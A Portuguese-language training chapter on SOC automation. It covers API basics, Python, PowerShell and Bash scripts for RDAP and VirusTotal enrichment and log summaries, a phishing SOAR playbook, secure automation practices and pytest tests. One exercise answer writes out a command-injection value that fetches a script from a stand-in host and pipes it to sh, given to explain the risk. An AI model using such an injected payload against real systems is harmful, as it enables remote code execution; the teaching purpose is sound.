---
title: Automação no SOC
description: "O que vale automatizar e o que não vale; o que é uma API e como conversar com ela (pedidos HTTP, JSON, chaves, códigos de status e limites); exemplos testados e explicados linha por linha em Python, PowerShell e Bash para enriquecer indicadores, resumir logs e consultar serviços; um playbook de SOAR para phishing; e como automatizar sem criar novos riscos, com segredos protegidos, testes e Git."
nivel: intermediario
prerequisitos:
  - computacao/programacao
  - deteccao/panorama
sidebar:
  order: 2
---

**Em poucas palavras:** um analista que consulta à mão a reputação de 30 IPs, copiando e colando entre cinco abas, gasta meia hora num trabalho que um script faz em segundos, sem errar de linha. Automatizar o repetitivo libera tempo para o que exige julgamento. Mas automação mal feita também cria problemas: chaves de API vazadas no repositório, scripts que bloqueiam o servidor errado, consultas que enviam dados internos para serviços públicos. Este capítulo parte do que você aprendeu em [Programação para analistas](/computacao/programacao/) e mostra como automatizar tarefas reais do SOC com segurança.

Automatize o que é repetitivo e determinístico (enriquecimento, coleta, formatação) para sobrar tempo para o que exige julgamento.

## O que automatizar

| Boa candidata à automação | Por quê | Má candidata (ou só com aprovação humana) | Por quê |
|---|---|---|---|
| Enriquecer indicadores (RDAP, reputação, GeoIP) | Repetitivo, sem efeito colateral | Isolar servidores críticos | Um erro para o negócio |
| Coletar contexto de um alerta (dono da máquina, últimos logins) | Sempre os mesmos passos | Desativar contas de executivos | Impacto alto, pede confirmação |
| Converter formatos, gerar relatórios | Mecânico | Decidir se um alerta é ataque | Exige julgamento |
| Verificar se as fontes de log estão chegando | Contínuo, fácil de esquecer | Apagar e-mails de todas as caixas | Irreversível se errar o filtro |

Uma regra prática: automatize por completo o que **lê**; peça aprovação para o que **altera**; e registre tudo.

## O que é uma API

Uma **API** (_Application Programming Interface_, "interface de programação de aplicações") é a porta que um sistema oferece para que **programas** conversem com ele, em vez de pessoas clicando numa tela. Quase toda ferramenta de segurança tem uma: o SIEM, o EDR, o VirusTotal, os serviços de RDAP.

A forma mais comum é a **API REST** sobre HTTP, a mesma base da web que você viu em [Modelos de camadas e protocolos](/redes/modelos-e-protocolos/):

<figure class="figura">
<a href="/figuras/api-rest.svg" title="Abrir a figura em tamanho cheio">
<picture>
<source media="(max-width: 50rem)" srcset="/figuras/api-rest-vertical.svg">
<img src="/figuras/api-rest.svg" width="1010" height="460" loading="lazy" alt="Figura 1, uma chamada de API REST entre o seu script e o serviço. Passo 1: o script envia GET /api/v3/files/&lt;hash&gt;, com o cabeçalho x-apikey: &lt;sua chave&gt;. Passo 2: o serviço responde 200 OK, com a resposta em JSON: {&quot;data&quot;: {&quot;attributes&quot;: {...}}}.">
</picture>
</a>
</figure>

| Conceito | O que é |
|---|---|
| **Endpoint** | O endereço de um recurso da API: `https://www.virustotal.com/api/v3/files/<hash>` |
| **Método** | O que se quer fazer: `GET` (ler), `POST` (criar ou enviar), `PUT`/`PATCH` (alterar), `DELETE` (apagar) |
| **Chave de API** (_API key_) ou **token** | A credencial que identifica quem está pedindo. É uma senha: trate como tal |
| **Corpo e resposta** | Os dados enviados e recebidos, quase sempre em JSON |
| **Código de status** | O resultado: `200` (sucesso), `401` (não autenticado, chave errada), `403` (sem permissão), `404` (não encontrado), `429` (pedidos demais), `5xx` (erro do servidor) |
| **Limite de requisições** (_rate limit_) | Quantos pedidos por minuto ou por dia são permitidos. Passou do limite, a API responde `429` |

## Python

Bibliotecas úteis: `requests` (APIs), `pandas` (planilhas e CSVs de log), `yara-python`, `splunk-sdk`, `msticpy` (notebooks de investigação da Microsoft) e `pySigma`. Bibliotecas de terceiros são instaladas com `pip`, de preferência dentro de um **ambiente virtual**, que isola as dependências de cada projeto:

```bash
python3 -m venv .venv
source .venv/bin/activate
pip install requests pandas
```

### Enriquecer IPs com RDAP

**Problema:** no caso **HP-01**, a investigação reuniu uma lista de IPs, alguns internos, alguns externos. Para cada IP **público**, você quer saber o bloco e o dono, sem consultar IPs internos (que não têm registro público e não devem sair da empresa).

```python
"""Enriquece uma lista de IPs com dados de registro (RDAP)."""
import ipaddress
import sys

import requests

RDAP = "https://rdap.org/ip/{}"


def eh_publico(ip: str) -> bool:
    return ipaddress.ip_address(ip).is_global


def consultar_rdap(ip: str) -> dict:
    resp = requests.get(RDAP.format(ip), timeout=15)
    resp.raise_for_status()
    dados = resp.json()
    return {
        "ip": ip,
        "bloco": f"{dados.get('startAddress')} - {dados.get('endAddress')}",
        "dono": dados.get("name"),
        "pais": dados.get("country", "?"),
    }


if __name__ == "__main__":
    for ip in sys.argv[1:]:
        if not eh_publico(ip):
            print(f"{ip}: privado ou reservado, não consultado")
            continue
        try:
            print(consultar_rdap(ip))
        except requests.RequestException as erro:
            print(f"{ip}: falha na consulta ({erro})")
```

| Trecho | O que faz |
|---|---|
| `ip: str` e `-> bool` | **Anotações de tipo** (_type hints_): documentam que a função recebe um texto e devolve verdadeiro ou falso. O Python não as exige, mas elas ajudam a ler e permitem que ferramentas encontrem erros |
| `ipaddress.ip_address(ip).is_global` | O módulo `ipaddress` sabe quais faixas são privadas (RFC 1918), de documentação (RFC 5737) ou especiais. `is_global` é verdadeiro só para IPs públicos de verdade |
| `requests.get(..., timeout=15)` | Faz o pedido HTTP `GET`. O `timeout` evita que o script fique preso para sempre se o serviço não responder. Diferente do `curl`, o `requests` **segue redirecionamentos** automaticamente, o que importa aqui, porque o `rdap.org` redireciona para o registro regional |
| `resp.raise_for_status()` | Se o código for de erro (4xx ou 5xx), lança uma exceção em vez de seguir com uma resposta inválida |
| `dados.get("country", "?")` | Lê um campo que pode não existir. O ARIN, por exemplo, não preenche `country` nesse nível |
| `try: ... except requests.RequestException` | Se a consulta de um IP falhar (rede, tempo esgotado, erro do serviço), registra e passa ao próximo, sem derrubar o script inteiro |

Execução:

```bash
python3 enriquecer.py 10.20.10.42 203.0.113.45 8.8.8.8 1.1.1.1
```

Saída (os dois últimos são dados reais de IPs públicos conhecidos):

```text
10.20.10.42: privado ou reservado, não consultado
203.0.113.45: privado ou reservado, não consultado
{'ip': '8.8.8.8', 'bloco': '8.8.8.0 - 8.8.8.255', 'dono': 'GOGL', 'pais': '?'}
{'ip': '1.1.1.1', 'bloco': '1.1.1.0 - 1.1.1.255', 'dono': 'APNIC-LABS', 'pais': 'AU'}
```

Repare que `203.0.113.45`, o IP do atacante no cenário fictício, também não foi consultado: ele pertence à faixa reservada para documentação. Num caso real, ele seria um IP público e seria enriquecido.

### Consultar um hash no VirusTotal

Consulta de hash na API v3 do VirusTotal, com chave lida do ambiente, timeout e tratamento de erros:

```python
import os
import sys
import requests

API = "https://www.virustotal.com/api/v3/files/{}"

def consultar_hash(sha256: str) -> dict | None:
    resp = requests.get(
        API.format(sha256),
        headers={"x-apikey": os.environ["VT_API_KEY"]},
        timeout=15,
    )
    if resp.status_code == 404:
        return None  # hash desconhecido pelo VirusTotal
    resp.raise_for_status()  # 401 = chave inválida, 429 = limite de requisições
    return resp.json()["data"]["attributes"]["last_analysis_stats"]

if __name__ == "__main__":
    for h in sys.argv[1:]:
        print(h, consultar_hash(h) or "desconhecido")
```

| Trecho | O que faz |
|---|---|
| `-> dict \| None` | A função devolve um dicionário **ou** `None` (nada), quando o hash não é conhecido. A sintaxe com `\|` exige Python 3.10 ou mais novo |
| `os.environ["VT_API_KEY"]` | Lê a chave de uma **variável de ambiente**, e não do código. Antes de rodar: `export VT_API_KEY='...'` no Bash |
| `headers={"x-apikey": ...}` | A API do VirusTotal recebe a chave nesse cabeçalho HTTP |
| `if resp.status_code == 404: return None` | Hash nunca visto pelo VirusTotal: não é erro, é uma resposta |
| `["data"]["attributes"]["last_analysis_stats"]` | Desce na estrutura do JSON até o resumo: quantos antivírus classificaram o arquivo como malicioso, suspeito, inofensivo ou não detectado |

Uma saída típica para um arquivo conhecido: `{'malicious': 58, 'suspicious': 0, 'undetected': 12, 'harmless': 0, ...}`. Interprete com cuidado: "0 detecções" não prova que um arquivo é seguro (pode ser malware novo), e algumas detecções isoladas podem ser falsos positivos de um único fabricante.

:::caution
A API pública do VirusTotal tem limite baixo de requisições por minuto e as consultas ficam visíveis para a plataforma. Nunca coloque a chave no código nem no repositório.
:::

Consultar um **hash** revela pouco (só que alguém procurou aquele hash). Enviar o **arquivo** é diferente: ele fica disponível para outros assinantes da plataforma. Nunca envie arquivos internos sem autorização.

### Resumir um CSV exportado do SIEM

Resumo rápido de um CSV exportado do SIEM:

```python
import pandas as pd

df = pd.read_csv("falhas_logon.csv", parse_dates=["timestamp"])
print(df.groupby("source_ip")["user"].agg(["count", "nunique"]).sort_values("count", ascending=False).head(20))
```

| Trecho | O que faz |
|---|---|
| `pd.read_csv(..., parse_dates=["timestamp"])` | Lê o CSV numa tabela (_DataFrame_) e converte a coluna `timestamp` em datas de verdade, que permitem filtrar e agrupar por tempo |
| `df.groupby("source_ip")["user"]` | Agrupa as linhas por IP de origem e olha a coluna de usuário |
| `.agg(["count", "nunique"])` | Para cada IP: quantas linhas (`count`) e quantos usuários distintos (`nunique`) |
| `.sort_values("count", ascending=False).head(20)` | Os 20 IPs com mais falhas |

Saída, para um arquivo de teste com oito linhas:

```text
              count  nunique
source_ip
192.0.2.31        4        4
203.0.113.77      3        1
10.20.10.88       1        1
```

É a mesma lógica das consultas de [Linguagens de consulta](/deteccao/linguagens-de-consulta/): `192.0.2.31` tentou 4 contas diferentes (padrão de spraying), `203.0.113.77` insistiu numa só (força bruta). O `pandas` é útil quando os dados já saíram do SIEM, por exemplo num CSV anexado a um caso.

## PowerShell

`Get-WinEvent` substitui o antigo `Get-EventLog` (que não existe no PowerShell 7):

```powershell
# Falhas de logon nas últimas 24h, agrupadas por IP de origem
Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4625; StartTime = (Get-Date).AddHours(-24) } |
  ForEach-Object {
    $dados = ([xml]$_.ToXml()).Event.EventData.Data
    [pscustomobject]@{
      Hora    = $_.TimeCreated
      Usuario = ($dados | Where-Object Name -eq 'TargetUserName').'#text'
      IP      = ($dados | Where-Object Name -eq 'IpAddress').'#text'
    }
  } | Group-Object IP | Sort-Object Count -Descending | Select-Object Count, Name
```

| Trecho | O que faz |
|---|---|
| `Get-WinEvent -FilterHashtable @{ ... }` | Busca os eventos 4625 do log de Segurança das últimas 24 horas. O filtro é aplicado pelo próprio Windows, o que é muito mais rápido que buscar tudo e filtrar depois |
| `([xml]$_.ToXml()).Event.EventData.Data` | Converte o evento para XML ([Windows](/fundamentos/windows/)) e pega a lista de campos `<Data Name="...">` |
| `($dados \| Where-Object Name -eq 'TargetUserName').'#text'` | Dentre os campos, escolhe o que tem `Name="TargetUserName"` e lê o texto dele. Usar o **nome** do campo é mais robusto do que usar a posição (`Properties[5]`), que pode mudar entre versões do Windows |
| `[pscustomobject]@{ ... }` | Monta um objeto novo com três propriedades: hora, usuário e IP |
| `Group-Object IP \| Sort-Object Count -Descending` | Agrupa por IP e ordena pela quantidade |

Outros comandos úteis: `Get-MpThreatDetection` (detecções do Defender), `Get-ScheduledTask`, `Get-CimInstance Win32_Service`, `Get-NetTCPConnection`.

## Bash

```bash
# IPs com mais falhas de senha no SSH
grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head

# O mesmo em sistemas que só usam o journal
journalctl -u ssh --since today | grep "Failed password" | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head

# Consultar uma API com curl e jq
curl -sL -H "Accept: application/json" "https://rdap.org/ip/8.8.8.8" | jq '.name, .country'
```

- A primeira linha está explicada em [Do log ao alerta](/logs/do-log-ao-alerta/).
- Na segunda, `journalctl -u ssh` lê o journal só da unidade `ssh` (no Ubuntu; em outras distribuições, `sshd`) e `--since today` limita ao dia de hoje ([Linux](/fundamentos/linux/)).
- Na terceira, `-L` faz o `curl` seguir o redirecionamento do `rdap.org` para o registro regional; `-H` acrescenta um cabeçalho pedindo JSON; o `jq` extrai dois campos. A saída é `"GOGL"` e `null` (o campo `country` não existe nessa resposta, e o `jq` mostra `null` em vez de falhar).

## Regex

Essencial para parsers. Em Python, grupos nomeados usam `(?P<nome>...)`:

```python
import re

LINHA = re.compile(
    r"Failed password for (?:invalid user )?(?P<usuario>\S+) from (?P<ip>[\d.]+) port (?P<porta>\d+)"
)
m = LINHA.search("Failed password for invalid user admin from 203.0.113.7 port 52144 ssh2")
print(m.groupdict())  # {'usuario': 'admin', 'ip': '203.0.113.7', 'porta': '52144'}
```

A novidade em relação a [Linguagens de consulta](/deteccao/linguagens-de-consulta/#regex) é o `(?:...)`: um grupo **não capturante**, que serve para tornar o trecho opcional com `?` sem criar um campo no resultado. `groupdict()` devolve só os grupos nomeados.

Teste expressões em regex101.com (selecionando o "sabor" certo: PCRE, Python, .NET...) antes de colocá-las em produção.

## APIs das ferramentas

Quase toda ferramenta de segurança tem API REST: Splunk (`/services/search/jobs`), Microsoft Sentinel e Defender (Microsoft Graph / Azure Resource Manager), Elastic (`_search`, `_query` para ES|QL), QRadar (`/api/ariel/searches`), EDRs e plataformas de CTI. Boas práticas:

- credenciais em cofre ou variável de ambiente, com o menor privilégio possível;
- timeout, retentativa com backoff e respeito aos limites de requisição;
- logs das ações automatizadas (quem, o quê, quando), principalmente das que alteram estado (bloquear, isolar, desabilitar conta).

**Retentativa com backoff** (_exponential backoff_) significa, ao receber um erro temporário como `429` ou `503`, esperar antes de tentar de novo, e dobrar a espera a cada nova falha (1 s, 2 s, 4 s...). Tentar de novo imediatamente, em laço, só piora a situação e pode fazer a sua chave ser bloqueada.

## Um playbook de SOAR para phishing

O playbook abaixo automatiza a parte mecânica da análise de um e-mail denunciado por um funcionário da Hanabi Pay. Os passos com ✋ exigem aprovação humana.

<figure class="figura">
<a href="/figuras/playbook-phishing.svg" title="Abrir a figura em tamanho cheio">
<picture>
<source media="(max-width: 50rem)" srcset="/figuras/playbook-phishing-vertical.svg">
<img src="/figuras/playbook-phishing.svg" width="1010" height="953" loading="lazy" alt="Figura 2, um playbook de SOAR para phishing. Começa quando alguém usa o botão “Reportar phishing”. Passos automáticos: 1, extrair remetente, assunto, links e anexos (hashes); 2, enriquecer com a reputação dos domínios e hashes e a idade dos domínios (RDAP); 3, buscar no Microsoft 365 quem mais recebeu o mesmo e-mail; 4, buscar no proxy se alguém acessou os links; 5, montar o resumo e abrir o caso para o N1. Passos humanos: 6, o analista confirma se é phishing (se não, fecha o caso e agradece ao funcionário; se sim, segue); 7, remover o e-mail de todas as caixas e bloquear o remetente e os domínios. Passo 8: se alguém acessou os links (passo 4), abrir o caso de possível conta comprometida. Nota: os passos 1 a 5 levam segundos para a automação e de 15 a 30 minutos para uma pessoa; o 6 e o 7 continuam humanos porque um erro de classificação apagaria e-mails legítimos de toda a empresa.">
</picture>
</a>
</figure>

Os passos 1 a 5 levam segundos para a automação e de 15 a 30 minutos para uma pessoa. Os passos 6 e 7 continuam humanos porque um erro de classificação apagaria e-mails legítimos de toda a empresa. O passo 8 liga este playbook ao de conta comprometida, que teria pegado o caso **HP-01** logo depois do clique.

## Automatizar com segurança

Scripts de automação têm credenciais poderosas e rodam sem supervisão. Por isso, eles próprios são alvos:

- **Segredos fora do código:** chaves e senhas em variáveis de ambiente ou num cofre (HashiCorp Vault, Azure Key Vault, AWS Secrets Manager). Uma chave commitada no Git continua no histórico mesmo depois de apagada do arquivo: se isso acontecer, **revogue a chave**.
- **Menor privilégio:** a conta usada pelo script de enriquecimento só precisa ler; não deve poder isolar máquinas.
- **Não confie na entrada:** o assunto de um e-mail, o nome de um arquivo, um campo de log vêm do atacante. Nunca os coloque dentro de um comando de shell ou de uma consulta montada com texto. Em Python, use `subprocess.run([...])` com uma **lista** de argumentos, nunca uma string com `shell=True`. É a injeção de comando de [Vulnerabilidades](/ameacas/vulnerabilidades/), agora do lado da defesa.
- **Dados que saem da empresa:** cada consulta a um serviço externo revela algo. Filtre IPs internos (como o script de RDAP faz) e não envie arquivos, e-mails ou nomes de clientes a serviços públicos.

## Git e testes

- Versione scripts, regras e playbooks em Git; mudanças passam por pull request.
- Escreva testes para parsers e funções de enriquecimento (por exemplo, com `pytest` e linhas de log de exemplo).
- Valide automações de ponta a ponta com **alertas sintéticos**: gere o evento num laboratório e confirme que o alerta dispara e que o playbook executa o que deveria.

Um teste mínimo para o script de RDAP, num arquivo `test_enriquecer.py`:

```python
from enriquecer import eh_publico


def test_ip_privado_nao_e_publico():
    assert not eh_publico("10.20.10.42")


def test_ip_de_documentacao_nao_e_publico():
    assert not eh_publico("203.0.113.45")


def test_ip_real_e_publico():
    assert eh_publico("8.8.8.8")
```

```bash
python3 -m pytest -q test_enriquecer.py
```

```text
...                                                                      [100%]
3 passed in 0.08s
```

Cada função que começa com `test_` é um teste; `assert` verifica uma condição e falha se ela for falsa. Os testes garantem que uma mudança futura no script não faça IPs internos começarem a ser enviados para fora sem que ninguém perceba. Cada ponto na saída é um teste que passou.

## Exercícios

1. Classifique como "automatizar por completo" ou "pedir aprovação": (a) consultar a reputação dos domínios de um alerta; (b) revogar as sessões de um usuário no Entra ID; (c) verificar a cada hora se o `FW01` enviou logs ao SIEM; (d) bloquear no firewall todo IP com reputação ruim.
2. Uma chamada a uma API devolve `429`. O que isso significa e o que o script deve fazer?
3. Por que o script de RDAP verifica `is_global` antes de consultar?
4. Um colega escreveu `subprocess.run(f"nslookup {dominio}", shell=True)`, com `dominio` vindo de um e-mail denunciado. Qual o risco?
5. Você percebe que commitou a chave do VirusTotal num repositório interno e a apagou no commit seguinte. O problema está resolvido?

<details>
<summary>Respostas comentadas</summary>

1. (a) Automatizar: só leitura. (b) Pedir aprovação, ou automatizar só em situações bem definidas e de alto risco (como um login confirmado de proxy reverso), porque derruba o trabalho do usuário. (c) Automatizar: só leitura, e muito útil. (d) Pedir aprovação, ou limitar fortemente: listas de reputação incluem IPs de CDN e de serviços compartilhados, e um bloqueio automático pode derrubar serviços legítimos.
2. _Too Many Requests_: o limite de requisições foi atingido. O script deve esperar (de preferência o tempo indicado no cabeçalho `Retry-After`, se houver) e tentar de novo com espera crescente, e reduzir o ritmo dos pedidos.
3. Para não enviar IPs internos (e reservados) a um serviço externo: eles não têm registro público, a consulta não serviria para nada e revelaria informações da rede interna.
4. **Injeção de comando**. Um "domínio" como `exemplo.com; curl http://192.0.2.200/x | sh` faria o shell executar o comando do atacante no servidor de automação, que costuma ter credenciais poderosas. O certo é `subprocess.run(["nslookup", dominio])`, sem shell, e validar a entrada antes.
5. Não. A chave continua no **histórico** do Git e pode ser recuperada por qualquer pessoa com acesso ao repositório. É preciso **revogar** a chave no VirusTotal e gerar outra. Reescrever o histórico ajuda, mas não substitui a revogação.

</details>

## Fontes

- Python Software Foundation. [venv](https://docs.python.org/3/library/venv.html), [ipaddress](https://docs.python.org/3/library/ipaddress.html) e [subprocess: Security Considerations](https://docs.python.org/3/library/subprocess.html#security-considerations).
- Requests. [Requests: HTTP for Humans](https://requests.readthedocs.io/); pandas. [User Guide](https://pandas.pydata.org/docs/user_guide/); pytest. [Documentation](https://docs.pytest.org/).
- VirusTotal. [API v3 reference](https://docs.virustotal.com/reference/overview).
- IETF. [RFC 9110: HTTP Semantics](https://www.rfc-editor.org/rfc/rfc9110) e [RFC 6585: Additional HTTP Status Codes](https://www.rfc-editor.org/rfc/rfc6585) (o código 429).
- IETF. [RFC 9083: JSON Responses for RDAP](https://www.rfc-editor.org/rfc/rfc9083).
- OWASP. [Secrets Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html) e [OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html).
- GitHub Docs. [Removing sensitive data from a repository](https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository).
- Microsoft Learn. [Get-WinEvent](https://learn.microsoft.com/powershell/module/microsoft.powershell.diagnostics/get-winevent).
